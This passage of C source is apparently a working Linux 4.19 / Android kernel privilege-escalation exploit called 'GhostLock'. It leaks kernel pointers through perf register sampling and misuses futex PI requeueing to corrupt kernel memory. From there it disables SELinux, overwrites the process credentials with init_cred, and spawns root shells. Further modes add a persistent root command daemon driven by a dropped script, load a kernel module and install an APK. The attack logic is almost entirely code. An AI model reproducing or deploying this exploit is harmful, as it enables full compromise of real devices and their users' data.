           (unsigned long long)bv, best, in_func);
    g_cur = bv;
    return 1;
}

static int leak_current_v3(void)
{
    enum { N = 8192 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64];
    int cnt[64];
    int nv = 0, i, k, n, best = 0, in_func = 0, agree = 0;
    uint64_t bv = 0;
    uint64_t lo = g_text + OFF_SCHEDULE;
    uint64_t hi = lo + LEN_SCHEDULE;

    n = collect_cs(rs, N, 4000);
    if (getenv("G12_HIST")) {
        printf("[cs] n=%d\n", n);
        for (i = 0; i < n && i < 12; i++)
            printf("   ip=+0x%llx x19=0x%llx x20=0x%llx x25=0x%llx\n",
                   (unsigned long long)(rs[i].ip - g_text),
                   (unsigned long long)rs[i].x19, (unsigned long long)rs[i].x20,
                   (unsigned long long)rs[i].x25);
    }
    if (getenv("G12_VALS")) {
        printf("[vals] samples inside __schedule window:\n");
        int shown = 0;
        for (i = 0; i < n && shown < 16; i++) {
            if (rs[i].ip < lo || rs[i].ip >= hi) continue;
            printf("   +%#llx  x25=%#llx  x20=%#llx  x19=%#llx\n",
                   (unsigned long long)(rs[i].ip - g_text),
                   (unsigned long long)rs[i].x25,
                   (unsigned long long)rs[i].x20,
                   (unsigned long long)rs[i].x19);
            shown++;
        }
    }
    for (i = 0; i < n; i++) {
        uint64_t v;
        if (rs[i].ip < lo || rs[i].ip >= hi) continue;
        in_func++;
        /* rq->curr is authoritative: __schedule does
         *   ldr x20, [x19, #0x930]
         * so x20 is a pointer the kernel itself just loaded from the runqueue.
         * Prefer it over x25 (which the function may have clobbered). */
        if (getenv("G12_VALS") && in_func <= 16)
            fprintf(stderr, "   +%#llx x25=%#llx x20=%#llx x19=%#llx\n",
                   (unsigned long long)(rs[i].ip - g_text),
                   (unsigned long long)rs[i].x25,
                   (unsigned long long)rs[i].x20,
                   (unsigned long long)rs[i].x19);
        v = rs[i].x20;
        if (rs[i].x25 == v) agree++;
        if (v < 0xffffff8000000000ULL || (v & 7)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    free(rs);
    if (!bv || best < 5) {
        printf("[!] current v3 failed (n=%d in_func=%d best=%d)\n", n, in_func, best);
        return 0;
    }
    printf("[+] current=0x%llx (cs x25, hits=%d/%d, x25==x20 %d)\n",
           (unsigned long long)bv, best, in_func, agree);
    g_cur = bv;
    return 1;
}

/* __arm64_sys_getuid loads current->cred into x8 (mrs sp_el0 / ldr x8,[x8,#0x7e8]);
 * a sample on the two instructions that follow still carries that pointer in x8. */
static uint64_t leak_cred(void)
{
    enum { N = 120000, NW = 2 };
    static const uint64_t win[NW] = { 0x5bc3cULL, 0x5bc40ULL };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64];
    int cnt[64];
    int nv = 0, i, k, w, n, best = 0, hits = 0;
    uint64_t bv = 0;

    if (!rs) return 0;
    n = collect(rs, N, 4);
    for (i = 0; i < n; i++) {
        uint64_t off = rs[i].ip - g_text, v;
        int m = 0;
        for (w = 0; w < NW; w++) if (off == win[w]) m = 1;
        if (!m) continue;
        hits++;
        v = rs[i].x8;
        if (!is_task_ptr(v)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    free(rs);
    printf("[cred] n=%d hits=%d best=%d cred=0x%llx\n",
           n, hits, best, (unsigned long long)bv);
    return bv;
}

/* record samples of another thread (tid) for dur_ms while it does syscalls */
static int collect_tid(pid_t tid, struct prec *out, int max, int dur_ms)
{
    int fd = perf_open((int)tid);
    size_t data_sz = 1 << 20;
    void *base;
    int n = 0;

    if (fd < 0) { printf("[!] perf tid open errno=%d\n", errno); return 0; }
    base = mmap(NULL, data_sz + 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (base == MAP_FAILED) { printf("[!] perf tid mmap errno=%d\n", errno); close(fd); return 0; }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    ms(dur_ms);
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    {
        struct perf_event_mmap_page *meta = base;
        unsigned char *data = (unsigned char *)base + 4096;
        uint64_t head = meta->data_head, tail = meta->data_tail;
        __sync_synchronize();
        while (tail < head && n < max) {
            struct perf_event_header hdr;
            size_t off = tail % data_sz;
            memcpy(&hdr, data + off, sizeof(hdr));
            if (hdr.size < sizeof(hdr) || tail + hdr.size > head) break;
            if (hdr.type == PERF_RECORD_SAMPLE) {
                unsigned char *p = data + off + sizeof(hdr);
                uint64_t regs[33];
                memcpy(&out[n].ip, p, 8);
                p += 16;
                memcpy(regs, p, sizeof(regs));
                out[n].sp = regs[31];
                out[n].x8 = regs[8];
                out[n].x19 = regs[19];
                out[n].x20 = regs[20];
                out[n].x25 = regs[25];
                n++;
            }
            tail += hdr.size;
        }
        meta->data_tail = tail;
    }
    munmap(base, data_sz + 4096);
    close(fd);
    return n;
}

/* ---------------- threads ------------------------------------------- */

static void *h_thr(void *a)
{
    (void)a;
    lock_pi(&g_fs->L);
    g_h_locked = 1;
    __sync_synchronize();
    waitv(&g_h_unlock);
    unlock_pi(&g_fs->L);
    return NULL;
}

static void *t1_thr(void *a)
{
    (void)a;
    g_tid_t1 = tid_of();
    waitv(&g_t1_go);
    lock_pi(&g_fs->L);           /* takes L after H unlocks */
    g_t1_owns_l = 1;
    __sync_synchronize();
    ms(20);
    g_t1_blocked_m1 = 1;
    printf("[T1] owns L=%d, now asking for M1=%d owner-pid=%d\n",
           g_fs->L, g_fs->M1, g_fs->M1 & 0x3fffffff);
    __sync_synchronize();
    g_t1_ret = lock_pi(&g_fs->M1);     /* blocks on T2 */
    g_t1_done = 1;
    printf("[T1] lock M1 -> %d %s\n", g_t1_ret, g_t1_ret ? strerror(-g_t1_ret) : "ok");
    __sync_synchronize();
    return NULL;
}

static void *t2_thr(void *a)
{
    (void)a;
    g_tid_t2 = tid_of();
    waitv(&g_t2_go);
    lock_pi(&g_fs->M1);
    g_t2_owns_m1 = 1;
    __sync_synchronize();
    ms(20);
    /* timed on purpose: this waiter has to leave W's pi_waiters before the
     * trigger, otherwise rt_mutex_adjust_prio_chain() sets requeue = false
     * and never calls rt_mutex_dequeue(). */
    g_t2_ret = lock_pi_to(&g_fs->M2, T2_TIMEOUT_MS);
    g_t2_done = 1;
    printf("[T2] lock M2 -> %d %s\n", g_t2_ret, g_t2_ret ? strerror(-g_t2_ret) : "ok");
    __sync_synchronize();
    return NULL;
}

static void stamp_waiter(void)
{
    unsigned char buf[0x108];
    int r;

    memset(buf, 0, sizeof(buf));
    *(uint16_t *)(buf + 0x08) = AF_INET;    /* gsr_group family  */
    *(uint16_t *)(buf + 0x88) = AF_INET;    /* gsr_source family */

    *(uint64_t *)(buf + STAMP_OFF(W_PC))    = g_pc;
    *(uint64_t *)(buf + STAMP_OFF(W_RIGHT)) = g_right;
    *(uint64_t *)(buf + STAMP_OFF(W_LEFT))  = 0;
    *(uint64_t *)(buf + STAMP_OFF(W_TASK))  = g_task;
    *(uint64_t *)(buf + STAMP_OFF(W_LOCK))  = g_lock;
    *(uint32_t *)(buf + STAMP_OFF(W_PRIO))  = 111;
    *(uint64_t *)(buf + STAMP_OFF(W_DLINE)) = 0;

    errno = 0;
    r = setsockopt(g_sock, IPPROTO_IP, MCAST_BLOCK_SOURCE, buf, sizeof(buf));
    g_stamp_ret = (r < 0) ? -errno : r;
}

static volatile int g_w_spin_go, g_w_spin_done;
static volatile uint64_t g_stack_base;

/* W samples *itself* while looping a syscall, so the recorded sp values are
 * kernel-stack addresses of this thread.  The stack block is picked by
 * MAJORITY VOTE over (sp & ~0x3fff), not by the minimum: PERF_SAMPLE_REGS_INTR
 * hands out get_irq_regs(), and a perf hrtimer firing in softirq context can
 * surface a STALE pt_regs of another task - a kworker/idle stack in the lowest
 * vmalloc range (measured 0xffffff8008010000 on thyme, vs W's real stack deep
 * in the vmalloc area).  Those stragglers are rare, so the real stack wins the
 * vote; the min picked them and poisoned every leak-derived VA. */
static void leak_own_stack(void)
{
    enum { NS = 8192 };
    struct prec *rs = malloc(NS * sizeof(*rs));
    uint64_t blocks[64];
    int bcnt[64];
    int n, i, k, nb = 0, ok = 0, best = 0;
    uint64_t lo = ~0ULL, maj = 0;

    if (!rs) return;
    n = collect(rs, NS, 0);
    for (i = 0; i < n; i++) {
        uint64_t sp = rs[i].sp, b;
        if ((sp >> 40) != 0xffffffULL) continue;
        if (sp < lo) lo = sp;
        ok++;
        b = sp & ~0x3fffULL;
        for (k = 0; k < nb; k++) if (blocks[k] == b) break;
        if (k == nb) { if (nb >= 64) continue; blocks[nb] = b; bcnt[nb] = 0; nb++; }
        if (++bcnt[k] > best) { best = bcnt[k]; maj = b; }
    }
    free(rs);
    if (ok < 16 || !maj) {
        printf("[!] W stack leak failed (n=%d ok=%d)\n", n, ok);
        return;
    }
    g_stack_base = maj;
    printf("[+] W stack: n=%d ok=%d lo_sp=0x%llx base=0x%llx (votes=%d/%d)\n",
           n, ok, (unsigned long long)lo, (unsigned long long)g_stack_base,
           best, ok);
}

static void *w_thr(void *a)
{
    /* the stage's own fset: a later stage reassigns g_fs, and this W must keep
     * cleaning its own stage's words */
    struct fset *fs = g_fs;
    int r;
    (void)a;
    g_tid_w = tid_of();
    leak_own_stack();
    __sync_synchronize();
    lock_pi(&fs->Bf);            /* Bf stays owned by W: trigger target */
    g_w_owns_bf = 1;
    __sync_synchronize();
    lock_pi(&fs->M2);            /* M2 stays owned by W: stage1 depth3 */
    g_w_owns_m2 = 1;
    __sync_synchronize();

    waitv(&g_w_queued);
    r = fut(&fs->L2, FUTEX_WAIT_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 0, NULL, &fs->L, 0);
    g_w_ret = r;
    g_w_returned = 1;
    __sync_synchronize();

    /* no syscall between the requeue and the deliberate stack write */
    waitv(&g_stamp_go);
    stamp_waiter();
    g_w_stamped = 1;
    __sync_synchronize();

    /* waits for stage_cleanup()'s request, then drops this task's dangling
     * pi_blocked_on - after the trigger window, which needs the forged node
     * still in place */
    {
        int seen = 0;
        for (;;) {
            if (fs->cl_req != seen) {
                seen = fs->cl_req;
                dangle_drop(fs);
            }
        }
    }
    return NULL;
}

static volatile unsigned char *g_prog;

/* Syscall-free progress channel: main only stores into a MAP_SHARED page, the
 * watcher thread does the actual file I/O, so a panic still leaves the last
 * reached step behind. */
static void *prog_thr(void *a)
{
    unsigned char last = 0;
    char b[64];
    (void)a;
    if (!g_prog) return NULL;
    for (;;) {
        unsigned char c = g_prog[0];
        if (c != last) {
            last = c;
            snprintf(b, sizeof(b), "prog=%c%c", c, (char)0);
            mark(b);
        }
        ms(50);
    }
    return NULL;
}

static void prog_open(void)
{
    int fd = open("/data/local/tmp/prog", O_RDWR | O_CREAT, 0644);
    if (fd < 0) { printf("[!] prog open errno=%d\n", errno); return; }
    if (ftruncate(fd, 4096) < 0) { printf("[!] prog truncate errno=%d\n", errno); }
    g_prog = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (g_prog == MAP_FAILED) { g_prog = NULL; printf("[!] prog mmap errno=%d\n", errno); }
    if (g_prog) g_prog[0] = 0;
    close(fd);
}

static volatile int g_logger_stop;

static void *logger_thr(void *a)
{
    char b[64];
    int i;
    (void)a;
    for (i = 0; i < 40 && !g_logger_stop; i++) {
        ms(200);
        snprintf(b, sizeof(b), "tick%02d", i);
        mark(b);
    }
    return NULL;
}

static void *hb_thr(void *a)
{
    (void)a;
    g_tid_hb = tid_of();
    waitv(&g_hb_go);
    g_hb_started = 1;
    __sync_synchronize();
    g_hb_ret = lock_pi(&g_fs->Bf);     /* FULL chainwalk consumer */
    g_hb_done = 1;
    __sync_synchronize();
    return NULL;
}

/* ---------------- main ---------------------------------------------- */

/* Read /sys/fs/selinux/enforce (world readable) so the exploit can verify for
 * itself whether the selinux_state write actually landed.  A stage has been
 * observed to complete without the rb_erase_cached write taking effect, so the
 * three writes are verified and retried instead of assumed. */
static int selinux_enforcing(void)
{
    char b[8];
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
    ssize_t n;

    if (fd < 0) return -1;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0) return -1;
    return (b[0] == '0') ? 0 : 1;
}

static int run_stage(uint64_t pc, uint64_t right);

/* One full GhostLock stage: create the dangling waiter and trigger the
 * rb_erase_cached write  *(right) = pc  (plus the collateral *(pc+8) = right).
 * Returns 0 on success.  W is left spinning so its stack stays mapped. */
static int run_stage(uint64_t pc, uint64_t right)
{
    /* Each stage gets its own futex words: a stage leaves its H_B blocked on
     * its Bf forever, and that lingering waiter sits in that stage's W's
     * pi_waiters tree.  Reusing the same addresses across stages would put
     * the old waiter into the next stage's trigger lock and break the requeue
     * condition (top_waiter != task_top_pi_waiter), so no write would happen. */
    static struct fset fss[32];
    static int nfs;
    pthread_t thH, thT1, thT2, thW, thHB;
    int r1, r2, i;

    if (nfs >= 32) { printf("[!] stage: out of futex slots\n"); return 1; }
    g_fs = &fss[nfs++];
    g_fs->L = g_fs->L2 = g_fs->M1 = g_fs->M2 = g_fs->Bf = g_fs->K = 0;
    g_fs->cl_req = g_fs->cl_done = g_fs->cl_ret = 0;

    g_pc = pc;
    g_right = right;

    g_h_locked = g_h_unlock = 0;
    g_t1_go = g_t1_owns_l = g_t1_blocked_m1 = 0; g_t1_ret = g_t1_done = 0;
    g_t2_go = g_t2_owns_m1 = g_t2_done = 0; g_t2_ret = 0;
    g_w_owns_bf = g_w_owns_m2 = g_w_queued = g_w_returned = 0; g_w_ret = 0;
    g_stamp_go = g_w_stamped = 0; g_stamp_ret = 0;
    g_hb_go = g_hb_started = g_hb_ret = g_hb_done = 0;
    g_stack_base = 0;

    pthread_create(&thW, NULL, w_thr, NULL);
    for (i = 0; i < 3000 && !g_stack_base; i++) ms(1);
    if (!g_stack_base) { printf("[!] stage: W stack leak failed\n"); return 1; }
    g_fake_lock = g_stack_base + 0x100;
    g_zero_val  = g_stack_base + 0x200;
    g_zero_tgt  = g_stack_base + 0x208;
    g_lock = g_fake_lock;

    pthread_create(&thH, NULL, h_thr, NULL);
    pthread_create(&thT1, NULL, t1_thr, NULL);
    pthread_create(&thT2, NULL, t2_thr, NULL);
    pthread_create(&thHB, NULL, hb_thr, NULL);

    waitv(&g_h_locked);
    waitv(&g_w_owns_bf);
    waitv(&g_w_owns_m2);

    g_t2_go = 1; __sync_synchronize();
    waitv(&g_t2_owns_m1);
    ms(120);

    g_t1_go = 1; __sync_synchronize();
    ms(150);
    g_h_unlock = 1; __sync_synchronize();
    if (!waitms(&g_t1_owns_l, 3000)) { printf("[!] stage: T1 did not take L\n"); return 1; }
    ms(150);
    waitv(&g_t1_blocked_m1);
    ms(250);

    g_w_queued = 1; __sync_synchronize();
    ms(250);
    r1 = cmp_requeue_pi(&g_fs->L2, &g_fs->L);
    /* every exit after the dance drops this stage's dangling pi_blocked_on
     * (stage_cleanup is a no-op while W is still inside the wait) */
    if (r1 != -EDEADLK) { printf("[!] stage: requeue#1=%d\n", r1); ms(200); stage_cleanup(g_fs); return 1; }

    g_fs->L = 0; __sync_synchronize();
    ms(50);
    r2 = cmp_requeue_pi(&g_fs->L2, &g_fs->L);
    (void)r2;
    if (!waitms(&g_w_returned, 3000)) { printf("[!] stage: W did not return\n"); stage_cleanup(g_fs); return 2; }

    if (!waitms(&g_t2_done, T2_TIMEOUT_MS + 3000)) { printf("[!] stage: T2 timeout\n"); stage_cleanup(g_fs); return 2; }

    g_stamp_go = 1; __sync_synchronize();
    if (!waitms(&g_w_stamped, 3000)) { printf("[!] stage: W did not stamp\n"); stage_cleanup(g_fs); return 2; }

    {
        int r = setpriority(PRIO_PROCESS, (id_t)g_tid_hb, -10);
        (void)r;
    }

    mark("pre-trigger");
    ms(30);   /* let the log writer flush: the marks around the trigger are
               * the only death-window evidence */
    g_hb_go = 1; __sync_synchronize();
    mark("post-go");
    /* H_B blocks in futex_lock_pi(Bf) forever (Bf stays owned by W); the
     * rb_erase_cached write happens synchronously inside that call as soon
     * as H_B is scheduled, well within this window.  Do not join H_B. */
    ms(300);
    /* the write is out and the trigger window is over: drop the stale
     * pi_blocked_on so this stage leaves nothing the kernel can walk later */
    stage_cleanup(g_fs);
    return 0;
}

/* ---------------- main ---------------------------------------------- */

static void show_ids(const char *tag)
{
    printf("[%s] uid=%d euid=%d gid=%d egid=%d\n", tag,
           (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid());
}

int main(int argc, char **argv)
{
    pthread_t thH, thT1, thT2, thW, thHB;
    int r1, r2, i;

    setvbuf(stdout, NULL, _IONBF, 0);
    {
        int ofd = open("/data/local/tmp/gl12.out", O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (ofd >= 0) { dup2(ofd, 1); dup2(ofd, 2); if (ofd > 2) close(ofd); }
    }
    if (argc > 1 && !strcmp(argv[1], "probe")) g_probe = 1;
    else if (argc > 1 && !strcmp(argv[1], "mid")) g_probe = 2;
    else if (argc > 1 && !strcmp(argv[1], "mid2")) g_probe = 3;
    else if (argc > 1 && !strcmp(argv[1], "mid3")) g_probe = 4;
    else if (argc > 1 && !strcmp(argv[1], "leak")) g_probe = 6;
    else if (argc > 1 && !strcmp(argv[1], "zero")) g_probe = 9;
    else if (argc > 1 && !strcmp(argv[1], "collat")) g_probe = 10;
    else if (argc > 1 && !strcmp(argv[1], "readprobe")) g_probe = 8;
    else if (argc > 1 && !strcmp(argv[1], "mapcred")) g_probe = 11;
    else if (argc > 1 && !strcmp(argv[1], "perfz")) g_probe = 12;
    else if (argc > 1 && !strcmp(argv[1], "erase")) g_probe = 13;
    else if (argc > 1 && !strcmp(argv[1], "comm")) g_probe = 16;
    else if (argc > 1 && !strcmp(argv[1], "noop")) g_probe = 15;
    else if (argc > 1 && !strcmp(argv[1], "spincred")) g_probe = 17;
    else if (argc > 1 && !strcmp(argv[1], "realcred")) g_probe = 18;
    else if (argc > 1 && !strcmp(argv[1], "spinonly")) g_probe = 19;
    else if (argc > 1 && !strcmp(argv[1], "ladder")) g_probe = 22;
    else if (argc > 1 && !strcmp(argv[1], "execsh")) g_probe = 23;
    else if (argc > 1 && !strcmp(argv[1], "sudo")) g_probe = 24;
    else if (argc > 1 && !strcmp(argv[1], "forkexec")) g_probe = 25;
    else if (argc > 1 && !strcmp(argv[1], "permissive")) g_probe = 26;
    else if (argc > 1 && !strcmp(argv[1], "seldel")) g_probe = 27;
    else if (argc > 1 && !strcmp(argv[1], "root")) g_probe = 28;
    else if (argc > 1 && !strcmp(argv[1], "rootsh")) g_probe = 29;
    else if (argc > 1 && !strcmp(argv[1], "rootd")) g_probe = 30;
    else if (argc > 1 && !strcmp(argv[1], "rootd3")) g_probe = 31;
    else if (argc > 1 && !strcmp(argv[1], "insmod")) g_probe = 51;
    else if (argc > 1 && !strcmp(argv[1], "sukisu")) g_probe = 52;
    /* mode 51: "insmod [ko]"  - load a module in this process, then exit
     * mode 52: "sukisu <ko> <setup.sh> [apk]" - load, then run a uid 0 setup
     *          script.  The module gets kln=<kallsyms_lookup_name> (not
     *          exported on 4.19) and level=3 (late load). */
    if (g_probe == 51 || g_probe == 52) {
        g_ko_path = (argc > 2) ? argv[2] : (g_probe == 52 ?
                    "/data/local/tmp/kernelsu-thyme.ko" : "/data/local/tmp/hello.ko");
        if (g_probe == 52 && argc > 3) g_sukisu_script = argv[3];
        if (g_probe == 52 && argc > 4) g_apk_path = argv[4];
        if (read_file_all(g_ko_path, &g_ko_buf, &g_ko_len)) {
            printf("[!] cannot stage %s: %s\n", g_ko_path, strerror(errno));
            mark("insmod-stage-failed");
            return 1;
        }
        printf("[insmod] staged %s (%zu bytes)\n", g_ko_path, g_ko_len);
        mark("insmod-staged");
    }
    printf("=== gl12: GhostLock 4.19 -> mode %d ===\n", g_probe);
    show_ids("start");

    g_sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (g_sock < 0) { perror("socket"); return 1; }

    mark("leak-start");
    if (!leak_slide()) return 1;
    /* current may be unavailable (perf register snapshots on this kernel land
     * at function entry, so getuid's x8 is the IP, not sp_el0).  The credential
     * path does not need current: we can patch the cred object itself. */
    /* current leak: v2 (__schedule x25==x20 after +0x64) is the ONLY accepted
     * source.  v1 leaked a vmap stack pointer (which passed the loose kernel
     * pointer check) and made r2 write to a wild address -> panic.  v4 (getuid
     * x8) is DISABLED for the same reason (see its comment).  If v2 cannot
     * produce a cross-checked pointer we must not write anything. */
    {
        int cur_ok = leak_current_v2();
        if (g_probe == 6) {
            if (cur_ok)
                printf("[leak] v2 = 0x%llx\n", (unsigned long long)g_cur);
            printf("[leak] cross-check: v2 again\n");
            if (leak_current_v2())
                printf("[leak] v2#2 = 0x%llx\n", (unsigned long long)g_cur);
            if (getenv("G12_V1")) {
                printf("[leak] diagnostic v1 (UNSAFE for writes):\n");
                if (leak_current()) printf("[leak] v1 = 0x%llx\n",
                                           (unsigned long long)g_cur);
            }
            return 0;
        }
        if (!cur_ok) {
            mark("leak-current-failed");
            printf("[!] current leak failed - refusing to write\n");
            return 1;
        }
        if (g_cur != 0 && ((g_cur >> 40) != 0xffffffULL || (g_cur & 7))) {
            mark("leak-current-invalid");
            printf("[!] current 0x%llx failed final validation\n",
                   (unsigned long long)g_cur);
            return 1;
        }
    }

    /* waiter->task is only consumed by wake_up_process() in the
     * "lock has no owner" exit of the chain; init_task is a valid
     * task_struct that is already TASK_RUNNING, so the wake is a no-op. */
    g_task = g_text + OFF_INIT_TASK;
    if (g_probe == 15 || getenv("G12_CRED")) {
        g_my_cred = leak_cred();
        if (!g_my_cred) { printf("[!] cred leak failed\n"); return 1; }
    }

    if (g_probe == 28 || g_probe == 29 || g_probe == 30 || g_probe == 31 ||
        g_probe == 51 || g_probe == 52) {
        /* Three writes in one process, each in its own stage:
         *   r1: *(selinux_state)      = &init_stack -> enforcing = 0
         *   r2: *(cur->cred)          = &init_cred  -> euid 0 (geteuid proves it)
         *   r3: *(cur->real_cred)     = &init_cred  -> uid 0
         * Only ->cred is written by r2, so /proc status (real_cred) still shows
         * 2000 even when the swap landed - geteuid() is the real signal.
         * Afterwards fork(): copy_creds() prepares a fresh cred object from
         * current->cred for a non-thread child, so the child has
         * cred == real_cred with uid 0 and can commit_creds/setresuid/exec
         * without tripping BUG_ON(cred != real_cred). */
        {
            int attempt, ok = 0;
            /* Same-boot late load: a previous mode 28 run already cleared
             * enforcing and left selinux_state permissive.  Re-running r1
             * would add a second dangling rt_waiter for no benefit, so skip
             * it when the sysfs state proves it is already off.  The SukiSU
             * 0017 repair still runs in init_module and fixes policycap[]. */
            if ((g_probe == 51 || g_probe == 52) && selinux_enforcing() == 0) {
                mark("r1-already-permissive");
                ok = 1;
            }
            for (attempt = 0; attempt < 3 && !ok; attempt++) {
                mark("r1-start");
                if (run_stage(g_text + OFF_INIT_STACK, g_text + OFF_SELINUX_STATE)) {
                    mark("r1-failed"); return 3;
                }
                mark("r1-done");
                if (selinux_enforcing() == 0) {
                    ok = 1;
                    mark("r1-verified");
                } else {
                    mark("r1-noeffect-retry");
                }
            }
            if (!ok) { mark("r1-give-up"); return 3; }
        }
        {
            int attempt, ok = 0;
            for (attempt = 0; attempt < 3 && !ok; attempt++) {
                if (run_stage(g_text + OFF_INIT_CRED, g_cur + TASK_CRED)) {
                    mark("r2-failed"); return 3;
                }
                mark("r2-done");
                if (geteuid() == 0) { ok = 1; mark("r2-verified"); }
                else mark("r2-noeffect-retry");
            }
            show_ids("after-r2(geteuid must be 0)");
            if (!ok) { mark("r2-give-up"); return 4; }
        }
        if (g_probe == 31) {
            int attempt, ok = 0;
            for (attempt = 0; attempt < 3 && !ok; attempt++) {
                if (run_stage(g_text + OFF_INIT_CRED, g_cur + 0x7e0)) {
                    mark("r3-failed"); return 3;
                }
                mark("r3-done");
                if (getuid() == 0) { ok = 1; mark("r3-verified"); }
                else mark("r3-noeffect-retry");
            }
            if (!ok) { mark("r3-give-up"); return 3; }
            show_ids("after-r3");
        }
        {
            long pid = syscall(__NR_clone, SIGCHLD, 0, 0, 0, 0);
            if (pid == 0) {
                if (g_probe == 51 || g_probe == 52) {
                    char params[96] = "";
                    char b[96];
                    long ir, sp;
                    int ie, st = 0;

                    /* Previous boot's ramoops records first: a panic inside
                     * init_module() reboots before anything can be read back. */
                    dump_pstore("/data/local/tmp/pstore");
                    /* MIUI blocks adb install for the shell uid but not for
                     * uid 0; a throwaway child keeps the install off this
                     * process while the module comes up below. */
                    if (g_probe == 52 && g_apk_path) {
                        sp = syscall(__NR_clone, SIGCHLD, 0, 0, 0, 0);
                        if (sp == 0) {
                            execl("/system/bin/pm", "pm", "install", "-r", g_apk_path, (char *)NULL);
                            _exit(127);
                        }
                        if (sp > 0) {
                            syscall(__NR_wait4, sp, &st, 0, 0);
                            printf("[apk] pm install -r %s -> st=%d\n", g_apk_path, st);
                            fflush(stdout);
                            ms(2000);   /* let PackageManagerService flush packages.list */
                        }
                    }
                    if (g_probe == 52)
                        snprintf(params, sizeof(params), "kln=0x%llx level=3",
                                 (unsigned long long)(g_text + OFF_KALLSYMS_LOOKUP_NAME));
                    /* only readable while the sysctl is off; see klog_save() */
                    dmesg_unrestrict();
                    ir = syscall(__NR_init_module, g_ko_buf, (unsigned long)g_ko_len, params);
                    ie = errno;
                    snprintf(b, sizeof(b), "insmod ret=%ld eno=%d", ir, ir ? ie : 0);
                    mark(b);
                    printf("[insmod] init_module = %ld (%s)\n", ir, ir ? strerror(ie) : "ok");
                    fflush(stdout);
                    klog_save("/data/local/tmp/kmsg-insmod.txt", "insmod");
                    if (ir != 0) {
                        mark(g_probe == 52 ? "sukisu-load-failed" : "insmod-failed");
                        _exit(5);
                    }
                    if (g_probe == 52 && g_sukisu_script) {
                        /* This child inherited init_cred, whose SID is the kernel
                         * domain, and system services (pm/am/cmd) are not
                         * reachable from there.  r1 left SELinux permissive, so
                         * the module's own domain can simply be entered; it
                         * exists because init_module() loaded the policy above.
                         *
                         * The script is forked rather than exec'd: init_module()
                         * restored enforcing, so this process (kernel domain) can
                         * no longer open /data/local/tmp/gl12.log, and the
                         * completion mark has to be written after the script by
                         * the one process that is still in the module's
                         * permissive domain.  An exec would replace it. */
                        int cf, w, st2 = 0;
                        long sp2;

                        cf = open("/proc/self/attr/current", O_WRONLY);
                        if (cf >= 0) {
                            w = write(cf, "u:r:ksu:s0", 11);
                            snprintf(b, sizeof(b), "ctx-ksu-%s", w == 11 ? "ok" : "ep");
                            mark(b);
                            close(cf);
                        } else {
                            mark("ctx-ksu-open-ep");
                        }
                        fflush(stdout);
                        sp2 = syscall(__NR_clone, SIGCHLD, 0, 0, 0, 0);
                        if (sp2 == 0) {
                            execl("/system/bin/sh", "sh", g_sukisu_script, (char *)NULL);
                            _exit(127);
                        }
                        if (sp2 > 0) syscall(__NR_wait4, sp2, &st2, 0, 0);
                        snprintf(b, sizeof(b), "sukisu-script st=%d", st2);
                        mark(b);
                        mark((st2 & 0xff) == 0 ? "sukisu-done" : "sukisu-failed");
                        fflush(stdout);
                        _exit((st2 & 0xff) == 0 ? 0 : 5);
                    }
                    _exit(0);
                }
                static char *const ep[] = { "PATH=/sbin:/system/sbin:/system/bin:/system/xbin", NULL };
                char *av28[] = { "sh", "-c",
                    "id; echo context=$(cat /proc/self/attr/current); "
                    "grep -E '^(Uid|Gid|CapEff)' /proc/self/status; getenforce; "
                    "touch /data/local/tmp/rootproof && chown 0:0 /data/local/tmp/rootproof && "
                    "ls -l /data/local/tmp/rootproof", NULL };
                char *av30[] = { "sh", "-c",
                    "while :; do echo $$ > /data/local/tmp/rootd.pid; "
                    "if [ -f /data/local/tmp/rootcmd.sh ]; then "
                    "mv /data/local/tmp/rootcmd.sh /data/local/tmp/rootcmd.run; "
                    "sh /data/local/tmp/rootcmd.run > /data/local/tmp/rootout 2>&1; fi; "
                    "sleep 1; done", NULL };
                char *av29[] = { "sh", "-c",
                    "id; echo context=$(cat /proc/self/attr/current); "
                    "grep -E '^(Uid|Gid|CapEff)' /proc/self/status; getenforce; "
                    "touch /data/local/tmp/rootproof && chown 0:0 /data/local/tmp/rootproof && "
                    "ls -l /data/local/tmp/rootproof; "
                    "echo '=== root shell ==='; exec /system/bin/sh", NULL };
                if (setresgid(0, 0, 0) < 0) printf("[!] child setresgid: %s\n", strerror(errno));
                if (g_probe == 30) {
                    /* detached root command channel: drop a script at
                     * /data/local/tmp/rootcmd.sh, read the root output from
                     * /data/local/tmp/rootout.  Nowhere near the dangling
                     * pi waiters, so it outlives this exploit process. */
                    setsid();
                    if (syscall(__NR_clone, SIGCHLD, 0, 0, 0, 0) == 0) {
                        execve("/system/bin/sh", av30, ep);
                        _exit(1);
                    }
                    _exit(0);
                }
                if (setresuid(0, 0, 0) < 0) printf("[!] child setresuid: %s\n", strerror(errno));
                show_ids("child");
                mark("child-exec");
                fflush(stdout);
                execve("/system/bin/sh", g_probe == 29 ? av29 : av28, ep);
                printf("[!] execve failed: %s\n", strerror(errno));
                _exit(127);
            } else {
                char b[64];
                int st = 0;
                snprintf(b, sizeof(b), "fork-pid=%ld", pid);
                mark(b);
                syscall(__NR_wait4, pid, &st, 0, 0);
                mark("wait4-done");
                printf("[+] root child exited st=%d\n", st);
                fflush(stdout);
                if (g_probe == 51 || g_probe == 52) {
                    /* Best effort only.  init_module() restored enforcing and
